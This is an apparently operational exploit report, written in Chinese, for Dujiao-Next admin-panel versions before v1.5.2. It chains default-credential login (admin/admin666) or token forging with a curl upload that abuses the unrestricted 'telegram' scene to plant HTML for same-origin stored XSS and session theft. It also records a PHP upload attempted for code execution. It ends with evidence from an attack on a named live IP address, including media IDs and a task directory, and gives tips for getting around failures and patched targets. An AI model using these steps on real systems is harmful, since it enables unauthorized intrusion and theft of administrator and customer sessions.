# Dujiao-Next v1.3.1 admin upload scene=telegram 任意扩展名上传 → 同源存储型 XSS（PHP 执行路径判死）

## 前置条件
1. 目标为 Dujiao-Next（Go+Vue3 发卡/后台），版本 < v1.5.2（v1.5.0 commit 3ae53014 修复）。版本判定可走 GitHub dujiao-next/dujiao-next 两 tag diff（N-day 定向）。
2. 一个超管 token，两条取法：
   - admin/admin666 弱口令 POST /api/v1/admin/login 取 24h JWT（本族目标弱口令概率高）；
   - config.yml admin secret（若已从源码/配置泄露拿到，形如 <REDACTED>）离线自签 tokenA（参照 finding 14555 手法）。
3. 基线自检：GET /api/v1/admin/authz/me 带 Bearer token → 200 {"admin_id":1,"is_super":true}。
   注意弱鉴权分叉：该接口无 token 裸打也回 200 + 空 data，别被空响应骗到，判据必须看 is_super。

## 上传（任意扩展名，白名单豁免）
curl -H "Authorization: Bearer $TOKEN" \
  -F "file=@payload.html;type=image/svg+xml" -F "scene=telegram" \
  https://<FAKA_HOST>/api/v1/admin/upload
判据：200 + {"status_code":0,"data":{"media_id":N,"url":"/uploads/telegram/YYYY/MM/<uuid>.html"}}
（非 422/400 即豁免成立；scene 其它值有扩展名白名单，只有 telegram 场景不限）。

## 回读确认同源存储型 XSS
GET https://<FAKA_HOST>/uploads/telegram/.../<uuid>.html
判据：200、Content-Type: text/html; charset=utf-8、响应头无 Content-Security-Policy / 无 X-Content-Type-Options / 无 Content-Disposition: attachment。
（v1.5.2 修复正是给全 /uploads 加 CSP sandbox;script-src 'none' + nosniff——回读时出现这些头即已修补。）
同 payload 内容含 <script> 即可在 <FAKA_HOST> 同源下盗 admin/用户会话。

## .php 直传与执行判死（重要边界）
同法传 zzq.php（type=image/png, scene=telegram）→ 200 落地 /uploads/telegram/.../xxx.php。
判定执行：GET 该路径经 faka/admin/shop 等全部 vhost 若只静态回显源码（<?php ... 原样输出、Content-Type: application/x-php 或 text/html）⇒ 该主机未启 PHP handler，RCE 路径封死，落马上限=存储型 XSS / 凭据钓鱼页 + .php 静态落点（可供同源站其它 PHP vhost 复核）。
本实例实测：全部 vhost（faka/admin/shop 200、api 200、www 404、pay 'Not Found'）均只静态回显 → PHP handler 关闭。

## 失败常见原因
- 422/400：scene 不是 telegram（其它场景有扩展名白名单）或目标已升 v1.5.2。
- 回读 403/被改写：上了 CDN/WAF 缓存层（本实例无 cf-cache 篡改）。
- 回读带 CSP sandbox / nosniff 头：v1.5.2 修复形态，换思路。
- token 失效：弱鉴权分叉会让你误判成功，务必先跑 authz/me 基线。

## N-day 溯源参照（上游 patch 原文，v1.5.2 3ae53014f2）
"所有上传文件一律禁止脚本：即使上传校验被绕过（如 telegram 场景不限扩展名、上游图片）" + /uploads 全量 CSP sandbox;script-src 'none' 与 nosniff。
同批 commit 94aa8b47：上游图片下载无 host 校验（SSRF + 磁盘写满）。

## 本实例证据摘要（2026-11-13，源站直连 173.249.200.229:443）
- probe .html：200 media_id=397，url=/uploads/telegram/2026/11/c4cde6c5-...-6d.html；匿名回读 200 text/html 原样回显 <h1>ZZQ16348</h1>，无 CSP/nosniff/attachment。
- zzq.php：200 media_id=398，url=/uploads/telegram/2026/11/a7b0bbe5-...657.php；全 vhost 静态回显不执行。
- 前一轮同点实测（finding 598）：probe14429.html 落 /uploads/telegram/2026/11/f7554acf-...html（media_id=157），匿名回读 200 text/html 字节一致（md5 61592cc330fe6cb0caacb986f5f6a7b1）。
- 产物目录：/opt/artex/data/tasks/15/i16345v/（releases.json、release_notes.txt、src/dujiao-next-1.3.1、src/dujiao-next-1.5.2、patch_upload_exec.txt、cmp.json、commits_1-7.json）。